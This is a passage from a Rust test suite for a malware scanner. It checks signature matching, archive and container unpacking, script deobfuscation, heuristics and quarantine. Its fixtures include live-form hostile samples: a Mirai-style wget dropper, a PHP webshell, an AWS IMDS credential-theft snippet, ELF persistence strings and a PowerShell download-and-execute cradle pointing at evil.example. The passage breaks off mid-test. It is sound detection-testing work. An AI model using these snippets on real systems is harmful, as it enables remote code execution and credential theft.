    assert!(hit2.as_deref().is_some_and(|s| s.starts_with("Feed.ioc.")), "got {hit2:?}");
    assert_eq!(Scanner::new(&db, &lim).scan(b"clean file bytes"), None);

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_pdf_uncompressed_after_flate_and_landlock_enforcement() {
    // Regression test from ClamAV's real `clam.pdf`: an uncompressed `/EmbeddedFile` object
    // right after a `/FlateDecode` object must NOT inherit the earlier object's `/Filter`.
    let mut enc = ZlibEncoder::new(Vec::new(), Compression::default());
    enc.write_all(b"page content").unwrap();
    let flate_bytes = enc.finish().unwrap();
    let mut pdf_doc = Vec::new();
    pdf_doc.extend_from_slice(b"%PDF-1.4\n14 0 obj\n<< /Filter /FlateDecode >>\nstream\n");
    pdf_doc.extend_from_slice(&flate_bytes);
    pdf_doc.extend_from_slice(b"\nendstream\nendobj\n15 0 obj\n<< /Type /EmbeddedFile /Length 12 >>\nstream\nEMBED_TARGET\nendstream\nendobj\n%%EOF\n");
    let streams = pdf::extract_streams(&pdf_doc, 1 << 20, 4 << 20);
    assert!(streams.iter().any(|s| s == b"page content"), "missing decoded flate stream");
    assert!(streams.iter().any(|s| s == b"EMBED_TARGET"), "missing uncompressed EmbeddedFile stream");

    // Verify Linux Landlock actively blocks disallowed FS reads and outbound TCP connect() in a child process!
    #[cfg(target_os = "linux")]
    {
        use crate::sandbox::{self, SandboxMode};
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let pid = unsafe { libc::fork() };
        if pid == 0 {
            let dir = std::env::temp_dir();
            let rep = sandbox::apply(SandboxMode::Strict, true, &[dir.as_path()], &[dir.as_path()], &[]);
            let code = match rep {
                Ok(r) if r.active => {
                    // 1. Disallowed FS path (/etc/passwd) MUST fail with EACCES
                    let fs_blocked = std::fs::read("/etc/passwd").is_err();
                    // 2. Outbound TCP connect() MUST fail with EACCES on ABI v4+
                    let net_blocked = !r.net_restricted || std::net::TcpStream::connect(("127.0.0.1", port)).is_err();
                    if fs_blocked && net_blocked { 0 } else { 2 }
                }
                _ => 3,
            };
            unsafe { libc::_exit(code) };
        }
        assert!(pid > 0);
        let mut status: libc::c_int = 0;
        unsafe { libc::waitpid(pid, &mut status, 0) };
        assert!(libc::WIFEXITED(status) && libc::WEXITSTATUS(status) == 0, "Landlock child check failed: status={status}");
    }
}

#[test]
fn test_v7_deep_containers_cdb_deobf_and_policy_signals() {
    let cdb = "Test.DoubleExt.Zip:CL_TYPE_ZIP:*:^[^/\\\\]+\\.pdf\\.exe$:*:*:*:*:*:\n";
    let ndb = "Test.SmuggledPayload:0:*:534d5547474c45445f4556494c5f5041594c4f4144\n"; // SMUGGLED_EVIL_PAYLOAD
    let (dir, db) = compile_sig_files("v7deep", &[("c.cdb", cdb), ("p.ndb", ndb)]);
    let lim = Limits::default();

    // 1. .cdb container filename regex rule inside a ZIP
    let mut zbuf = std::io::Cursor::new(Vec::new());
    {
        let mut zw = zip::ZipWriter::new(&mut zbuf);
        zw.start_file("invoice.pdf.exe", zip::write::SimpleFileOptions::default()).unwrap();
        zw.write_all(b"harmless bytes").unwrap();
        zw.finish().unwrap();
    }
    let zip_bytes = zbuf.into_inner();
    assert_eq!(Scanner::new(&db, &lim).scan(&zip_bytes), Some("Test.DoubleExt.Zip".into()));

    // 2. JPEG + trailing ZIP polyglot detection + --alert-polyglot policy
    let mut z2 = std::io::Cursor::new(Vec::new());
    {
        let mut zw = zip::ZipWriter::new(&mut z2);
        zw.start_file("payload.txt", zip::write::SimpleFileOptions::default()).unwrap();
        zw.write_all(b"xx SMUGGLED_EVIL_PAYLOAD yy").unwrap();
        zw.finish().unwrap();
    }
    let mut poly = b"\xFF\xD8\xFF\xE0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00".to_vec();
    poly.extend_from_slice(&z2.into_inner());
    let rep = Scanner::new(&db, &lim).scan_report(&poly, false);
    assert_eq!(rep.detected_type, "jpeg");
    assert!(rep.signals.is_polyglot);
    assert_eq!(rep.matches, vec!["Test.SmuggledPayload"]);

    let plim = Limits {
        alert_polyglot: true,
        ..Limits::default()
    };
    let mut clean_z = std::io::Cursor::new(Vec::new());
    {
        let mut zw = zip::ZipWriter::new(&mut clean_z);
        zw.start_file("a.txt", zip::write::SimpleFileOptions::default()).unwrap();
        zw.write_all(b"benign").unwrap();
        zw.finish().unwrap();
    }
    let mut clean_poly = b"\xFF\xD8\xFF\xE0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00".to_vec();
    clean_poly.extend_from_slice(&clean_z.into_inner());
    assert_eq!(Scanner::new(&db, &plim).scan(&clean_poly), Some("Heuristics.Policy.Polyglot".into()));

    // 3. SVG script detection + --alert-svg-script
    let svg = b"<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>";
    let slim = Limits {
        alert_svg_script: true,
        ..Limits::default()
    };
    let srep = Scanner::new(&db, &slim).scan_report(svg, false);
    assert_eq!(srep.detected_type, "svg");
    assert!(srep.signals.has_svg_script);
    assert_eq!(srep.matches, vec!["Heuristics.Policy.SvgScript"]);

    // 4. PDF /JS octal-escaped literal extraction & has_pdf_js signal (proves unescaping + child scan!)
    let pdf_js = b"%PDF-1.4\n1 0 obj << /S /JavaScript /JS (var x='SMUGGLED\\137EVIL\\137PAYLOAD';) >> endobj\n%%EOF\n";
    let prep = Scanner::new(&db, &lim).scan_report(pdf_js, false);
    assert!(prep.signals.has_pdf_js);
    assert_eq!(prep.matches, vec!["Test.SmuggledPayload"]);

    // 5. HTML smuggling `atob(...)` & PowerShell `-enc <UTF-16LE base64>` deobfuscation
    // base64("SMUGGLED_EVIL_PAYLOAD") = "U01VR0dMRURfRVZJTF9QQVlMT0FE"
    let html_smug = b"<html><script>var x = atob(\"U01VR0dMRURfRVZJTF9QQVlMT0FE\");</script></html>";
    assert_eq!(Scanner::new(&db, &lim).scan(html_smug), Some("Test.SmuggledPayload".into()));
    // UTF-16LE base64 of "SMUGGLED_EVIL_PAYLOAD"
    const B64: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let u16_bytes: Vec<u8> = b"SMUGGLED_EVIL_PAYLOAD".iter().flat_map(|&b| [b, 0]).collect();
    let mut ps_b64 = String::new();
    for ch in u16_bytes.chunks(3) {
        let n = ((ch[0] as u32) << 16) | ((*ch.get(1).unwrap_or(&0) as u32) << 8) | (*ch.get(2).unwrap_or(&0) as u32);
        ps_b64.push(B64[((n >> 18) & 63) as usize] as char);
        ps_b64.push(B64[((n >> 12) & 63) as usize] as char);
        ps_b64.push(if ch.len() > 1 { B64[((n >> 6) & 63) as usize] as char } else { '=' });
        ps_b64.push(if ch.len() > 2 { B64[(n & 63) as usize] as char } else { '=' });
    }
    let ps = format!("powershell.exe -NoP -enc {ps_b64}");
    assert_eq!(Scanner::new(&db, &lim).scan(ps.as_bytes()), Some("Test.SmuggledPayload".into()));

    // 6. OneNote embedded FileDataStoreObject
    let mut one = vec![
        0xE4, 0x52, 0x5C, 0x7B, 0x8C, 0xD8, 0xA7, 0x4D,
        0xAE, 0xB1, 0x53, 0x78, 0xD0, 0x29, 0x96, 0xD3,
        0, 0, 0, 0,
    ];
    one.extend_from_slice(&[
        0xE7, 0x16, 0xE3, 0xBD, 0x65, 0x26, 0x11, 0x45,
        0xA4, 0xC4, 0x8D, 0x4D, 0x0B, 0x7A, 0x9E, 0xAC,
    ]);
    let pay = b"xx SMUGGLED_EVIL_PAYLOAD yy";
    one.extend_from_slice(&(pay.len() as u64).to_le_bytes());
    one.extend_from_slice(&[0u8; 12]);
    one.extend_from_slice(pay);
    let orep = Scanner::new(&db, &lim).scan_report(&one, false);
    assert_eq!(orep.detected_type, "onenote");
    assert_eq!(orep.matches, vec!["Test.SmuggledPayload"]);

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_fuzz_regressions() {
    // Regression: non-ASCII UTF-8 bytes immediately after '%' in RFC-2231 MIME boundary*0*
    let bad_mime = b"Content-Type: multipart/mixed; boundary*0*=utf-8''caf%C\xef\xbf\xbd; boundary*1*=%2\xef\xbf\xbdfoo\r\n\r\n--x\r\nhi\r\n";
    let _ = mime::extract_parts(bad_mime, 65536);

    // Regression: non-ASCII UTF-8 bytes immediately after '\x' in YARA string literal
    let bad_yara = "rule r { strings: $a = \"\\x\u{00ef}\" condition: $a }";
    let (rules, skipped) = crate::yara::parse_yara_file(bad_yara.as_bytes());
    assert!(rules.is_empty() && !skipped.is_empty());
}

#[test]
fn test_rar_xar_and_pdf_aes256() {
    let (dir, db) = compile_sig_files(
        "rar_xar",
        &[("t.ndb", "Test.Payload:0:*:5041594c4f41445f484954\n")], // "PAYLOAD_HIT"
    );
    let lim = Limits::default();

    // 1. RAR4 Store archive containing "PAYLOAD_HIT"
    let payload = b"hello PAYLOAD_HIT world";
    let fname = b"evil.txt";
    let mut rar = Vec::new();
    rar.extend_from_slice(b"Rar!\x1A\x07\x00");
    // Main header (type 0x73, size 13)
    rar.extend_from_slice(&[0x00, 0x00, 0x73, 0x00, 0x00, 13, 0x00, 0, 0, 0, 0, 0, 0]);
    // File header (type 0x74, size = 32 + fname.len(), method = 0x30 Store)
    let hsize = (32 + fname.len()) as u16;
    rar.extend_from_slice(&[0x00, 0x00, 0x74, 0x00, 0x80]);
    rar.extend_from_slice(&hsize.to_le_bytes());
    rar.extend_from_slice(&(payload.len() as u32).to_le_bytes()); // pack_sz
    rar.extend_from_slice(&(payload.len() as u32).to_le_bytes()); // unp_sz
    rar.push(2); // host_os
    rar.extend_from_slice(&0u32.to_le_bytes()); // crc
    rar.extend_from_slice(&0u32.to_le_bytes()); // ftime
    rar.push(29); // unp_ver
    rar.push(0x30); // Store
    rar.extend_from_slice(&(fname.len() as u16).to_le_bytes());
    rar.extend_from_slice(&0u32.to_le_bytes()); // attr
    rar.extend_from_slice(fname);
    rar.extend_from_slice(payload);
    assert_eq!(Scanner::new(&db, &lim).scan(&rar), Some("Test.Payload".into()));

    // 2. Encrypted RAR5 archive flags `signals.is_encrypted`
    let mut enc_rar5 = Vec::new();
    enc_rar5.extend_from_slice(b"Rar!\x1A\x07\x01\x00");
    enc_rar5.extend_from_slice(&[0, 0, 0, 0, 4, 4, 0, 0, 0]); // CRC + hdr_sz=4 + htype=4 (Encryption)
    let mut enc_lim = lim.clone();
    enc_lim.alert_encrypted = true;
    let rep = Scanner::new(&db, &enc_lim).scan_report(&enc_rar5, false);
    assert!(rep.signals.is_encrypted);
    assert_eq!(rep.matches, vec!["Heuristics.Encrypted.RAR"]);

    // 3. macOS XAR archive containing compressed PAYLOAD_HIT
    let mut z_pay = Vec::new();
    {
        let mut enc = ZlibEncoder::new(&mut z_pay, Compression::default());
        enc.write_all(payload).unwrap();
    }
    let toc_xml = format!(
        "<xar><toc><file><name>Payload</name><data><offset>0</offset><length>{}</length><size>{}</size><encoding style=\"application/x-gzip\"/></data></file></toc></xar>",
        z_pay.len(),
        payload.len()
    );
    let mut z_toc = Vec::new();
    {
        let mut enc = ZlibEncoder::new(&mut z_toc, Compression::default());
        enc.write_all(toc_xml.as_bytes()).unwrap();
    }
    let mut xar = Vec::new();
    xar.extend_from_slice(b"xar!");
    xar.extend_from_slice(&28u16.to_be_bytes());
    xar.extend_from_slice(&1u16.to_be_bytes());
    xar.extend_from_slice(&(z_toc.len() as u64).to_be_bytes());
    xar.extend_from_slice(&(toc_xml.len() as u64).to_be_bytes());
    xar.extend_from_slice(&1u32.to_be_bytes());
    xar.extend_from_slice(&z_toc);
    xar.extend_from_slice(&z_pay);
    assert_eq!(Scanner::new(&db, &lim).scan(&xar), Some("Test.Payload".into()));

    // 4. Windows `.lnk` Shell Link with suspicious PowerShell -enc command -> extracts + flags suspicious_lnk
    let mut lnk = vec![0u8; 76];
    lnk[..20].copy_from_slice(&[
        0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00, 0x00, 0x00,
        0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
    ]);
    // LinkFlags: HasArguments (0x20) | IsUnicode (0x80)
    lnk[20..24].copy_from_slice(&(0xA0u32).to_le_bytes());
    let arg_str = "powershell.exe -NoP PAYLOAD_HIT";
    let u16s: Vec<u16> = arg_str.encode_utf16().collect();
    lnk.extend_from_slice(&(u16s.len() as u16).to_le_bytes());
    for u in u16s {
        lnk.extend_from_slice(&u.to_le_bytes());
    }
    let lrep = Scanner::new(&db, &lim).scan_report(&lnk, false);
    assert_eq!(lrep.detected_type, "lnk");
    assert!(lrep.signals.suspicious_lnk);
    assert_eq!(lrep.matches, vec!["Test.Payload"]);
    // Also verify `--alert-lnk` fires even without signature match
    let mut lnk_clean = vec![0u8; 76];
    lnk_clean[..20].copy_from_slice(&lnk[..20]);
    lnk_clean[20..24].copy_from_slice(&(0x20u32).to_le_bytes()); // ANSI args
    let cmd_s = b"cmd.exe /c whoami";
    lnk_clean.extend_from_slice(&(cmd_s.len() as u16).to_le_bytes());
    lnk_clean.extend_from_slice(cmd_s);
    let mut lnk_lim = lim.clone();
    lnk_lim.alert_lnk = true;
    let lrep2 = Scanner::new(&db, &lnk_lim).scan_report(&lnk_clean, false);
    assert!(lrep2.signals.suspicious_lnk);
    assert_eq!(lrep2.matches, vec!["Heuristics.Policy.SuspiciousLnk"]);

    // 5. PE Authenticode detection (`signals.signed`)
    let mut pe = vec![0u8; 0x300];
    pe[0] = b'M'; pe[1] = b'Z';
    pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
    pe[0x80..0x84].copy_from_slice(b"PE\0\0");
    pe[0x80 + 20..0x80 + 22].copy_from_slice(&0xe0u16.to_le_bytes()); // opt_sz
    pe[0x98..0x9a].copy_from_slice(&0x010bu16.to_le_bytes()); // PE32
    // DataDirectory[4] at opt_off + 128 = 0x98 + 0x80 = 0x118
    pe[0x118..0x11c].copy_from_slice(&0x200u32.to_le_bytes()); // cert file offset
    pe[0x11c..0x120].copy_from_slice(&32u32.to_le_bytes());    // cert size
    // WIN_CERTIFICATE at 0x200: dwLength=32, wRevision=0x0200, wType=0x0002, DER SEQUENCE 0x30
    pe[0x200..0x204].copy_from_slice(&32u32.to_le_bytes());
    pe[0x204..0x206].copy_from_slice(&0x0200u16.to_le_bytes());
    pe[0x206..0x208].copy_from_slice(&0x0002u16.to_le_bytes());
    pe[0x208] = 0x30;
    assert!(crate::unpack::has_authenticode(&pe));
    let prep = Scanner::new(&db, &lim).scan_report(&pe, false);
    assert!(prep.signals.signed);

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_fuzz_regressions_elf_overflow_and_corrupt_7z() {
    // 1. Crafted 64-bit ELF with phoff/shoff near usize::MAX must not overflow in elf_info
    let mut elf = vec![0u8; 64];
    elf[0..4].copy_from_slice(b"\x7fELF");
    elf[4] = 2; // ELF64
    elf[5] = 1; // little-endian
    elf[32..40].copy_from_slice(&(u64::MAX - 2).to_le_bytes()); // e_phoff
    elf[40..48].copy_from_slice(&(u64::MAX - 2).to_le_bytes()); // e_shoff
    elf[54..56].copy_from_slice(&56u16.to_le_bytes());          // e_phentsize
    elf[56..58].copy_from_slice(&4u16.to_le_bytes());           // e_phnum
    elf[58..60].copy_from_slice(&64u16.to_le_bytes());          // e_shentsize
    elf[60..62].copy_from_slice(&4u16.to_le_bytes());           // e_shnum
    let info = crate::filetype::elf_info(&elf).expect("elf_info should parse header cleanly");
    assert!(info.ep.is_none());
    assert!(info.sections.is_empty());

    // 2. Crafted 193-byte corrupt 7z with zeroed SignatureHeader (previously triggered 3.23 GB OOM / hang)
    let mut bad7z = vec![0u8; 193];
    bad7z[0..6].copy_from_slice(b"7z\xBC\xAF\x27\x1C");
    bad7z[32..].fill(0x17);
    let ext = crate::containers::extract_7z(&bad7z, 512 << 10, 2 << 20, 64);
    assert!(ext.items.is_empty());
    assert!(!ext.encrypted_seen);

    // 3. OneNote WebApp tag (`\x15\x12\x00\x44`) at EOF must not panic slicing 3-byte length header
    let eof_one = b"AAA\x15\x12\x00\x44";
    assert!(crate::containers::extract_onenote_files(eof_one, 512 << 10, 2 << 20).is_empty());

    // 4. Self-referencing Fat Mach-O (`slice_off = 0`) must not infinitely recurse / stack-overflow
    let mut fat_loop = vec![0u8; 32];
    fat_loop[0..4].copy_from_slice(&[0xCA, 0xFE, 0xBA, 0xBE]);
    fat_loop[4..8].copy_from_slice(&1u32.to_be_bytes());   // nfat = 1
    fat_loop[16..20].copy_from_slice(&0u32.to_be_bytes());  // slice_off = 0 (self!)
    fat_loop[20..24].copy_from_slice(&32u32.to_be_bytes()); // slice_sz = 32
    assert!(crate::filetype::macho_info(&fat_loop).is_none());
}

#[cfg(feature = "endpoint")]
#[test]
fn test_quarantine_vault_roundtrip_and_feed_registry() {
    let dir = std::env::temp_dir().join(format!("scour_quar_test_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let sample = dir.join("dropper.exe");
    let payload = b"MZ\x90\x00SUPER_SECRET_MALWARE_PAYLOAD_BYTES";
    std::fs::write(&sample, payload).unwrap();

    let mut vault = crate::agent::QuarantineVault::open(dir.join("vault")).unwrap();
    let res = crate::agent::ScanResult {
        clean: false,
        verdict: "infected".into(),
        matches: vec!["Win.Test.Dropper".into()],
        detected_type: "pe".into(),
        blake3: blake3::hash(payload).to_hex().to_string(),
        size: payload.len() as u64,
        ml_model: None,
        ml_score: None,
    };
    let entry = vault.quarantine_file(&sample, &res).unwrap();
    assert!(!sample.exists(), "original file should be removed after quarantine");
    assert_eq!(vault.list().len(), 1);

    // Verify stored blob is XOR-masked (does NOT contain cleartext payload!)
    let stored = std::fs::read(dir.join("vault").join(format!("{}.quar", entry.id))).unwrap();
    assert!(stored.starts_with(b"SCQR\x01\0\0\0"));
    assert!(!stored.windows(10).any(|w| w == b"SUPER_SECR"), "quarantined blob must be XOR-masked");

    // Re-open vault from disk ledger and restore cleanly
    let mut vault2 = crate::agent::QuarantineVault::open(dir.join("vault")).unwrap();
    assert_eq!(vault2.list().len(), 1);
    let restored = vault2.restore(&entry.id).unwrap();
    assert_eq!(restored, sample);
    assert_eq!(std::fs::read(&sample).unwrap(), payload);
    assert!(vault2.list().is_empty());

    // Verify feed registry lists expected feeds
    let feeds_txt = crate::update::list_feeds_text();
    for id in ["clamav", "malwarebazaar", "eset", "yara-forge", "sanesecurity", "amnesty"] {
        assert!(feeds_txt.contains(id), "missing feed {id}");
    }
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_ign2_wildcards_and_yara_indicator_filtering() {
    let dir = std::env::temp_dir().join(format!("scour_ign2_test_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let yar = r#"
rule DITEKSHEN_INDICATOR_OLE_Remotetemplate {
    strings: $a = "REMOTE_TEMPLATE_TRIGGER"
    condition: $a
}
rule Exact_Ignored_Rule {
    strings: $a = "EXACT_IGNORE_TRIGGER"
    condition: $a
}
rule Glob_Ignored_Family_V2 {
    strings: $a = "GLOB_IGNORE_TRIGGER"
    condition: $a
}
rule Real_Malware_Rule {
    strings: $a = "REAL_MALWARE_TRIGGER"
    condition: $a
}
"#;
    let ign2 = "# local allow-list\nExact_Ignored_Rule\nYara.Glob_Ignored_*\n";
    std::fs::write(dir.join("rules.yar"), yar).unwrap();
    std::fs::write(dir.join("local.ign2"), ign2).unwrap();
    let out = dir.join("out.scdb");
    crate::compile::compile_with_opts(
        std::slice::from_ref(&dir),
        &out,
        crate::compile::CompileOptions {
            include_pua: false,
            skip_yara_indicators: true,
            ignore_sigs: vec![],
        },
    )
    .unwrap();
    let db = crate::db::Db::open(&out).unwrap();
    let lim = Limits::default();
    assert_eq!(Scanner::new(&db, &lim).scan(b"xx REMOTE_TEMPLATE_TRIGGER yy"), None);
    assert_eq!(Scanner::new(&db, &lim).scan(b"xx EXACT_IGNORE_TRIGGER yy"), None);
    assert_eq!(Scanner::new(&db, &lim).scan(b"xx GLOB_IGNORE_TRIGGER yy"), None);
    assert_eq!(
        Scanner::new(&db, &lim).scan(b"xx REAL_MALWARE_TRIGGER yy"),
        Some("Yara.Real_Malware_Rule".into())
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_linux_cloud_unpackers_ar_rpm_lz4_and_tar_longname() {
    // 1. Unix `ar` / `.deb` archive wrapping an EICAR payload
    let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
    let mut ar = b"!<arch>\n".to_vec();
    let hdr = format!("{:<16}{:<12}{:<6}{:<6}{:<8}{:<10}`\n", "payload.bin/", "0", "0", "0", "100644", eicar.len());
    ar.extend_from_slice(hdr.as_bytes());
    ar.extend_from_slice(eicar);
    if eicar.len() & 1 == 1 { ar.push(b'\n'); }
    let items = crate::containers::extract_ar(&ar, 1 << 20, 4 << 20, 64);
    assert_eq!(items.len(), 1);
    assert_eq!(items[0].name, "payload.bin");
    assert_eq!(items[0].data, eicar);

    // 2. RPM v3 lead + empty Signature & Main headers + raw gzip payload
    let mut rpm = vec![0u8; 96];
    rpm[..5].copy_from_slice(&[0xED, 0xAB, 0xEE, 0xDB, 3]);
    rpm.extend_from_slice(b"\x8e\xad\xe8\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00");
    rpm.extend_from_slice(b"\x8e\xad\xe8\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00");
    rpm.extend_from_slice(b"PAYLOAD_CPIO_DATA");
    assert_eq!(crate::containers::extract_rpm_payload(&rpm), Some(&b"PAYLOAD_CPIO_DATA"[..]));

    // 3. LZ4 frame with a compressed block (literals + back-reference match)
    let mut lz4 = vec![0x04, 0x22, 0x4D, 0x18, 0x60, 0x40, 0x82]; // magic, FLG(v1,B.Indep), BD, HC
    // Block: token 0x52 = 5 literals ("ABCDE") + match len (2+4=6) at offset 5 -> "ABCDEABCDEA"
    let blk = [0x52u8, b'A', b'B', b'C', b'D', b'E', 5, 0];
    lz4.extend_from_slice(&(blk.len() as u32).to_le_bytes());
    lz4.extend_from_slice(&blk);
    lz4.extend_from_slice(&0u32.to_le_bytes()); // end mark
    let dec = crate::containers::extract_lz4(&lz4, 1 << 20).expect("lz4 decode");
    assert_eq!(dec, b"ABCDEABCDEA");
}

#[test]
fn test_upx_elf_unpack_le_and_be_stored_blocks() {
    let inner = b"\x7fELF_INNER_MIRAI_MARKER_PAYLOAD_1234567890";
    // Build minimal LE ELF with `l_info` ("UPX!") + `p_info` + `b_info` stored block (method=0)
    let mut elf = vec![0u8; 64];
    elf[..6].copy_from_slice(b"\x7fELF\x01\x01");
    elf.extend_from_slice(&0u32.to_le_bytes()); // l_checksum
    elf.extend_from_slice(b"UPX!");
    elf.extend_from_slice(&[0, 0, 14, 12]); // l_lsize, l_version, l_format
    elf.extend_from_slice(&0u32.to_le_bytes()); // p_progid
    elf.extend_from_slice(&(inner.len() as u32).to_le_bytes()); // p_filesize
    elf.extend_from_slice(&(inner.len() as u32).to_le_bytes()); // p_blocksize
    // b_info: sz_unc, sz_cpr, method=0, filter=0, cto=0, unused=0
    elf.extend_from_slice(&(inner.len() as u32).to_le_bytes());
    elf.extend_from_slice(&(inner.len() as u32).to_le_bytes());
    elf.extend_from_slice(&[0, 0, 0, 0]);
    elf.extend_from_slice(inner);
    let out = crate::unpack::extract_upx(&elf, 1 << 20);
    assert_eq!(out.len(), 1);
    assert_eq!(out[0], inner);

    // Same for big-endian ELF (MIPS BE)
    let mut elf_be = vec![0u8; 64];
    elf_be[..6].copy_from_slice(b"\x7fELF\x01\x02");
    elf_be.extend_from_slice(&0u32.to_be_bytes());
    elf_be.extend_from_slice(b"UPX!");
    elf_be.extend_from_slice(&[0, 0, 14, 12]);
    elf_be.extend_from_slice(&0u32.to_be_bytes());
    elf_be.extend_from_slice(&(inner.len() as u32).to_be_bytes());
    elf_be.extend_from_slice(&(inner.len() as u32).to_be_bytes());
    elf_be.extend_from_slice(&(inner.len() as u32).to_be_bytes());
    elf_be.extend_from_slice(&(inner.len() as u32).to_be_bytes());
    elf_be.extend_from_slice(&[0, 0, 0, 0]);
    elf_be.extend_from_slice(inner);
    let out_be = crate::unpack::extract_upx(&elf_be, 1 << 20);
    assert_eq!(out_be.len(), 1);
    assert_eq!(out_be[0], inner);
}

#[test]
fn test_yara_module_parity_and_count_sums() {
    let dir = std::env::temp_dir().join(format!("scour_yara_mod_test_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let yar = r#"
import "elf"
import "pe"
rule Elf_Exec_Rule {
    strings: $s = "SECRET_LINUX_C2"
    condition: elf.type == elf.ET_EXEC and elf.machine == elf.EM_X86_64 and $s
}
rule Count_Sum_One {
    strings:
        $a = "ALPHA_SIG"
        $b = "BETA_SIG"
        $c = "GAMMA_SIG"
    condition:
        ( #a + #b + #c ) == 1
}
rule Pe_Imphash_Or_Chain {
    condition:
        uint16(0) == 0x5A4D and (
            pe.imphash() == "00000000000000000000000000000001" or
            pe.imphash() == "00000000000000000000000000000002"
        )
}
"#;
    std::fs::write(dir.join("mod.yar"), yar).unwrap();
    let out = dir.join("out.scdb");
    crate::compile::compile(std::slice::from_ref(&dir), &out).unwrap();
    let db = crate::db::Db::open(&out).unwrap();
    let lim = Limits::default();

    // Synthetic 64-bit x86_64 ET_EXEC ELF containing SECRET_LINUX_C2
    let mut elf = vec![0u8; 128];
    elf[..6].copy_from_slice(b"\x7fELF\x02\x01");
    elf[16..18].copy_from_slice(&2u16.to_le_bytes()); // ET_EXEC
    elf[18..20].copy_from_slice(&62u16.to_le_bytes()); // EM_X86_64
    elf[80..95].copy_from_slice(b"SECRET_LINUX_C2");
    assert_eq!(Scanner::new(&db, &lim).scan(&elf), Some("Yara.Elf_Exec_Rule".into()));
    // Plain text with the same string must NOT match Elf_Exec_Rule
    assert_eq!(Scanner::new(&db, &lim).scan(b"SECRET_LINUX_C2"), None);

    // Count sum == 1: matches with exactly 1 hit, rejects 0 or 2 hits
    assert_eq!(Scanner::new(&db, &lim).scan(b"xx BETA_SIG yy"), Some("Yara.Count_Sum_One".into()));
    assert_eq!(Scanner::new(&db, &lim).scan(b"ALPHA_SIG and BETA_SIG"), None);
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_linux_unix_cloud_heuristics() {
    let eval = |data: &[u8], kind: crate::filetype::Kind| {
        let mut c = crate::heur::Collector::new(crate::url::extract::Policy::Alert);
        c.visit(data, kind, 0, 0);
        c.finish()
    };
    // 1. Mirai-style multi-arch shell dropper
    let sh = b"#!/bin/sh\ncd /tmp\nfor a in mips mipsel arm7 sh4 x86_64; do wget http://45.33.12.9/$a -O b && chmod +x b && ./b; rm -f b; done\n";
    let r = eval(sh, crate::filetype::Kind::Text);
    assert!(r.suspicious(), "expected shell dropper suspicious, got score {}", r.score);

    // 2. PHP webshell
    let php = b"<?php if(isset($_POST['c'])){ system($_POST['c']); } ?>";
    let r = eval(php, crate::filetype::Kind::Text);
    assert!(r.suspicious(), "expected php webshell suspicious, got score {}", r.score);

    // 3. AWS ECS cloud IMDS credential theft
    let imds = b"<?php $u = getenv('AWS_CONTAINER_CREDENTIALS_RELATIVE_URI'); echo file_get_contents('http://169.254.170.2'.$u); ?>";
    let r = eval(imds, crate::filetype::Kind::Text);
    assert!(r.suspicious(), "expected cloud IMDS theft suspicious, got score {}", r.score);

    // 4. ELF botkiller + embedded persistence
    let mut elf = vec![0u8; 64];
    elf[..6].copy_from_slice(b"\x7fELF\x02\x01");
    elf.extend_from_slice(b"/proc/self/exe\0/proc/%d/exe\0/proc/%d/maps\0bashlite\0brickerbot\0crontab -l\0@reboot /tmp/.x\0wget -q http://1.2.3.4/x\0");
    let r = eval(&elf, crate::filetype::Kind::Elf);
    assert!(r.suspicious(), "expected ELF botkiller+persist suspicious, got score {}", r.score);

    // 5. Clean shell script must score 0
    let clean = b"#!/bin/sh\necho 'hello world'\nls -la /etc\n";
    let r = eval(clean, crate::filetype::Kind::Text);
    assert_eq!(r.score, 0);
}

#[test]
fn test_script_deobfuscation_ps1_js_vbs() {
    use flate2::{write::GzEncoder, Compression};
    use std::io::Write;

    // 1. PowerShell FromBase64String + GzipStream (both inline concat and variable-stored)
    let secret = b"IEX (New-Object Net.WebClient).DownloadString('http://evil.example/payload.ps1')";
    let mut gz = GzEncoder::new(Vec::new(), Compression::default());
    gz.write_all(secret).unwrap();
    let gz_bytes = gz.finish().unwrap();
    let b64 = encode_b64_test(&gz_bytes);
    let ps_inline = format!(
        "$m = [Convert]::FromBase64String('{}' + '{}'); New-Object IO.Compression.GzipStream($m, 0)",
        &b64[..b64.len() / 2],
        &b64[b64.len() / 2..]
    );
    let blobs = crate::containers::extract_deobfuscated_blobs(ps_inline.as_bytes(), 1 << 20, 4 << 20);
    assert!(blobs.iter().any(|b| b == secret), "expected gunzipped PS1 payload from inline FromBase64String");

    // Variable-stored base64 >= 256 chars (use varied payload so gzipped+b64 exceeds 256 bytes)
    let mut long_secret = secret.to_vec();
    for i in 0..260u32 {
        long_secret.push(b'!' + ((i.wrapping_mul(37).wrapping_add(i / 3)) % 90) as u8);
    }
    let mut gz2 = GzEncoder::new(Vec::new(), Compression::default());
    gz2.write_all(&long_secret).unwrap();
    let b64_long = encode_b64_test(&gz2.finish().unwrap());
    assert!(b64_long.len() >= 256, "len={}", b64_long.len());
